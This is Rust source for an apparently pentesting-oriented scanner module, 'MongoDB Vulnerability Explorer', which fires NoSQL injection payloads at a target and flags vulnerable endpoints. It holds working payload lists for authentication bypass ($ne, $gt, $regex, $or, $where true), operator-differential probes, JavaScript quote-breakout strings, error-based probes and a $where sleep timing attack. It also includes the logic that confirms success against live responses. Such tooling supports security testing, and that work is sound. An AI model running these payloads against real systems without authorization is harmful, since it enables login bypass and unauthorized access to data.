use nosqlmap_module_api::{
    self as nosqlmap, async_trait,
    discovery::{EntryPoint, Observation},
    rmp_serde,
    wit_helpers::execute_injection,
};

struct MongoExplorer;

struct Vector {
    title: &'static str,
    payload: serde_json::Value,
    level: u8,
    risk: u8,
}

struct DifferentialVector {
    title: &'static str,
    true_p: serde_json::Value,
    false_p: serde_json::Value,
    level: u8,
    risk: u8,
}

#[async_trait]
impl nosqlmap::Module for MongoExplorer {
    async fn new() -> Self {
        Self
    }

    async fn handle_exploration(
        &mut self,
        target: EntryPoint,
    ) -> nosqlmap::Result {
        let mut observations = Vec::new();

        let is_whole = target.path.len() == 1
            && (target.path[0] == "__NOSQLMAP_WHOLE_BODY__"
                || target.path[0] == "__NOSQLMAP_WHOLE_QUERY__");

        if is_whole {
            observations
                .extend(self.check_auth_bypass_extensive(&target).await);
        } else {
            observations.extend(self.check_operators_exhaustive(&target).await);
            observations
                .extend(self.check_js_breakouts_exhaustive(&target).await);
            observations
                .extend(self.check_error_based_exhaustive(&target).await);
            observations
                .extend(self.check_time_based_exhaustive(&target).await);
        }

        Ok(rmp_serde::to_vec(&observations).unwrap())
    }
}

impl MongoExplorer {
    fn json_to_query_pairs(
        &self,
        prefix: &str,
        value: &serde_json::Value,
        pairs: &mut Vec<(String, String)>,
    ) {
        match value {
            serde_json::Value::Object(map) => {
                for (k, v) in map {
                    let new_prefix = if prefix.is_empty() {
                        k.clone()
                    } else {
                        format!("{}[{}]", prefix, k)
                    };
                    self.json_to_query_pairs(&new_prefix, v, pairs);
                }
            },
            serde_json::Value::Array(arr) => {
                for (i, v) in arr.iter().enumerate() {
                    let new_prefix = format!("{}[{}]", prefix, i);
                    self.json_to_query_pairs(&new_prefix, v, pairs);
                }
            },
            _ => {
                pairs.push((
                    prefix.to_string(),
                    value.to_string().trim_matches('"').to_string(),
                ));
            },
        }
    }

    async fn check_auth_bypass_extensive(
        &self,
        target: &EntryPoint,
    ) -> Vec<Observation> {
        let mut findings = Vec::new();
        let vectors = vec![
            Vector {
                title: "Auth Bypass ($ne)",
                payload: serde_json::json!({"username": {"$ne": null}, "password": {"$ne": null}}),
                level: 1,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass ($ne numeric)",
                payload: serde_json::json!({"username": {"$ne": 1}, "password": {"$ne": 1}}),
                level: 1,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass ($gt)",
                payload: serde_json::json!({"username": {"$gt": ""}, "password": {"$gt": ""}}),
                level: 1,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass ($gt numeric)",
                payload: serde_json::json!({"username": {"$gt": -1}, "password": {"$gt": -1}}),
                level: 1,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass (Regex admin)",
                payload: serde_json::json!({"username": "admin", "password": {"$regex": ".*"}}),
                level: 2,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass (In list)",
                payload: serde_json::json!({"username": {"$in": ["admin", "root", "administrator"]}, "password": {"$gt": ""}}),
                level: 2,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass ($or match)",
                payload: serde_json::json!({"$or": [{"username": {"$ne": null}}, {"password": {"$ne": null}}]}),
                level: 4,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass ($where true)",
                payload: serde_json::json!({"$where": "true"}),
                level: 3,
                risk: 2,
            },
            Vector {
                title: "Auth Bypass (Unicode Bypass)",
                payload: serde_json::json!({"username": {"$regex": "\u{002e}\u{002a}"}, "password": {"$gt": ""}}),
                level: 5,
                risk: 1,
            },
            Vector {
                title: "Auth Bypass ($expr length)",
                payload: serde_json::json!({"$expr": {"$gt": [{"$strLenCP": "$password"}, 0]}}),
                level: 5,
                risk: 2,
            },
        ];

        let baseline_res = execute_injection(
            &target.provider,
            target.handle,
            target.original_value.clone(),
        )
        .await;

        let bad_payload = serde_json::json!({"username": "nosqlmap_bad_user", "password": "nosqlmap_bad_password"});
        let bad_res = execute_injection(
            &target.provider,
            target.handle,
            serde_json::to_vec(&bad_payload).unwrap(),
        )
        .await;

        for v in vectors {
            if target.level < v.level || target.risk < v.risk {
                continue;
            }

            let final_payload = match target.pt_type {
                nosqlmap::discovery::EntryPointType::UrlParameter
                | nosqlmap::discovery::EntryPointType::FormParameter => {
                    let mut pairs = Vec::new();
                    self.json_to_query_pairs("", &v.payload, &mut pairs);
                    let mut serializer =
                        form_urlencoded::Serializer::new(String::new());
                    for (k, v) in pairs {
                        serializer.append_pair(&k, &v);
                    }
                    serializer.finish().into_bytes()
                },
                _ => serde_json::to_vec(&v.payload).unwrap(),
            };

            if let Ok(res) = execute_injection(
                &target.provider,
                target.handle,
                final_payload.clone(),
            )
            .await
            {
                let mut is_vuln = false;
                if res.status == 200 || res.status == 302 {
                    let diff_from_bad = match &bad_res {
                        Ok(bad) => !res.is_similar_to(bad),
                        Err(_) => true,
                    };

                    let diff_from_base = match &baseline_res {
                        Ok(base) => {
                            if base.status != 200 && base.status != 302 {
                                true
                            } else {
                                !res.is_similar_to(base)
                            }
                        },
                        Err(_) => true,
                    };

                    if diff_from_bad && diff_from_base {
                        is_vuln = true;
                    }
                }

                if is_vuln {
                    findings.push(Observation {
                        title: format!("MongoDB {}", v.title),
                        payload: String::from_utf8_lossy(&final_payload).to_string(),
                        description: format!("Combinatorial bypass successful: status code {}. Evidence body size: {} bytes.", res.status, res.body.len()),
                        is_vulnerable: true,
                        evidence_true: Some(res.body),
                        evidence_false: None,
                    });
                }
            }
        }
        findings
    }

    async fn check_operators_exhaustive(
        &self,
        target: &EntryPoint,
    ) -> Vec<Observation> {
        let mut findings = Vec::new();
        let diffs = vec![
            DifferentialVector {
                title: "Inequality ($ne)",
                true_p: serde_json::json!({"$ne": "nosqlmap_rand"}),
                false_p: serde_json::json!({"$eq": "nosqlmap_rand"}),
                level: 1,
                risk: 1,
            },
            DifferentialVector {
                title: "Comparison ($gt vs $lt)",
                true_p: serde_json::json!({"$gt": ""}),
                false_p: serde_json::json!({"$lt": ""}),
                level: 1,
                risk: 1,
            },
            DifferentialVector {
                title: "Existence ($exists)",
                true_p: serde_json::json!({"$exists": true}),
                false_p: serde_json::json!({"$exists": false}),
                level: 2,
                risk: 1,
            },
            DifferentialVector {
                title: "Type ($type string)",
                true_p: serde_json::json!({"$type": 2}),
                false_p: serde_json::json!({"$type": 99}),
                level: 2,
                risk: 1,
            },
            DifferentialVector {
                title: "Regex (Universal)",
                true_p: serde_json::json!({"$regex": ".*"}),
                false_p: serde_json::json!({"$regex": "nosqlmap_no_match"}),
                level: 3,
                risk: 1,
            },
            DifferentialVector {
                title: "Expression Match ($expr)",
                true_p: serde_json::json!({"$expr": {"$eq": [1, 1]}}),
                false_p: serde_json::json!({"$expr": {"$eq": [1, 0]}}),
                level: 5,
                risk: 1,
            },
        ];

        for v in diffs {
            if target.level < v.level || target.risk < v.risk {
                continue;
            }
            let t_bytes = serde_json::to_vec(&v.true_p).unwrap();
            let f_bytes = serde_json::to_vec(&v.false_p).unwrap();
            let res_t = execute_injection(
                &target.provider,
                target.handle,
                t_bytes.clone(),
            )
            .await;
            let res_f = execute_injection(
                &target.provider,
                target.handle,
                f_bytes.clone(),
            )
            .await;

            if let (Ok(t), Ok(f)) = (res_t, res_f)
                && !t.is_similar_to(&f)
            {
                findings.push(Observation {
                    title: format!("MongoDB {}", v.title),
                    payload: format!("TRUE: {}", String::from_utf8_lossy(&t_bytes)),
                    description: format!("Differential evidence: Structural response change detected between operators. Status: {} vs {}.", t.status, f.status),
                    is_vulnerable: true,
                    evidence_true: Some(t.body),
                    evidence_false: Some(f.body),
                });
            }
        }
        findings
    }

    async fn check_js_breakouts_exhaustive(
        &self,
        target: &EntryPoint,
    ) -> Vec<Observation> {
        let mut findings = Vec::new();
        let breakouts = vec![
            DifferentialVector {
                title: "JS Breakout (Quote balancing)",
                true_p: serde_json::json!("'; return true; //"),
                false_p: serde_json::json!("'; return false; //"),
                level: 3,
                risk: 2,
            },
            DifferentialVector {
                title: "JS Breakout (Double Quote)",
                true_p: serde_json::json!("\"; return true; //"),
                false_p: serde_json::json!("\"; return false; //"),
                level: 3,
                risk: 2,
            },
            DifferentialVector {
                title: "JS $where Boolean",
                true_p: serde_json::json!({"$where": "true"}),
                false_p: serde_json::json!({"$where": "false"}),
                level: 3,
                risk: 2,
            },
        ];

        for v in breakouts {
            if target.level < v.level || target.risk < v.risk {
                continue;
            }
            let t_bytes = serde_json::to_vec(&v.true_p).unwrap();
            let f_bytes = serde_json::to_vec(&v.false_p).unwrap();
            if let (Ok(t), Ok(f)) = (
                execute_injection(
                    &target.provider,
                    target.handle,
                    t_bytes.clone(),
                )
                .await,
                execute_injection(&target.provider, target.handle, f_bytes)
                    .await,
            ) && !t.is_similar_to(&f)
            {
                findings.push(Observation {
                    title: format!("MongoDB {}", v.title),
                    payload: format!("TRUE: {}", String::from_utf8_lossy(&t_bytes)),
                    description: "Breakout successful: The application logic was altered via script injection, causing template divergence.".to_string(),
                    is_vulnerable: true,
                    evidence_true: Some(t.body),
                    evidence_false: Some(f.body),
                });
            }
        }
        findings
    }

    async fn check_error_based_exhaustive(
        &self,
        target: &EntryPoint,
    ) -> Vec<Observation> {
        let mut findings = Vec::new();
        let payloads = vec![
            Vector {
                title: "Invalid Operator",
                payload: serde_json::json!({"$nosqlmap_invalid": 1}),
                level: 1,
                risk: 1,
            },
            Vector {
                title: "Broken Syntax",
                payload: serde_json::json!("' ; return "),
                level: 2,
                risk: 1,
            },
        ];

        for v in payloads {
            if target.level < v.level || target.risk < v.risk {
                continue;
            }
            let p_bytes = serde_json::to_vec(&v.payload).unwrap();
            if let Ok(res) = execute_injection(
                &target.provider,
                target.handle,
                p_bytes.clone(),
            )
            .await
            {
                let body = String::from_utf8_lossy(&res.body).to_lowercase();
                let sigs = [
                    "mongoerror",
                    "syntaxerror",
                    "unknown operator",
                    "failed to parse",
                    "exception",
                    "stack trace",
                    "unterminated string",
                    "bad value",
                ];
                if let Some(found_sig) =
                    sigs.iter().find(|&&s| body.contains(s))
                {
                    findings.push(Observation {
                        title: format!("MongoDB Error-based ({})", v.title),
                        payload: v.payload.to_string(),
                        description: format!("Database leak evidence: The response body contains a specific NoSQL error signature ('{}').", found_sig),
                        is_vulnerable: true,
                        evidence_true: Some(res.body),
                        evidence_false: None,
                    });
                }
            }
        }
        findings
    }

    async fn check_time_based_exhaustive(
        &self,
        target: &EntryPoint,
    ) -> Vec<Observation> {
        let mut findings = Vec::new();
        let sleep_ms = 1000;
        let payloads = vec![Vector {
            title: "Time-based ($where sleep)",
            payload: serde_json::json!({"$where": format!("sleep({})", sleep_ms)}),
            level: 3,
            risk: 3,
        }];

        for v in payloads {
            if target.level < v.level || target.risk < v.risk {
                continue;
            }
            let p_bytes = serde_json::to_vec(&v.payload).unwrap();
            if let Ok(res) = execute_injection(
                &target.provider,
                target.handle,
                p_bytes.clone(),
            )
            .await
                && res.duration_ms >= sleep_ms
            {
                findings.push(Observation {
                    title: format!("MongoDB {}", v.title),
                    payload: v.payload.to_string(),
                    description: format!("Time-based evidence: Server response delayed by {}ms (Expected ~{}ms).", res.duration_ms, sleep_ms),
                    is_vulnerable: true,
                    evidence_true: Some(res.body),
                    evidence_false: None,
                });
            }
        }
        findings
    }
}

use nosqlmap_module_api::manifest::{Manifest, Metadata};

nosqlmap::register_module!(
    MongoExplorer,
    manifest = Manifest {
        produces: &[nosqlmap::report::SCAN_OBSERVATIONS_PROTOCOL],
        ..Manifest::new(Metadata {
            can_explore: true,
            ..Metadata::new("MongoDB Vulnerability Explorer")
        })
    },
);
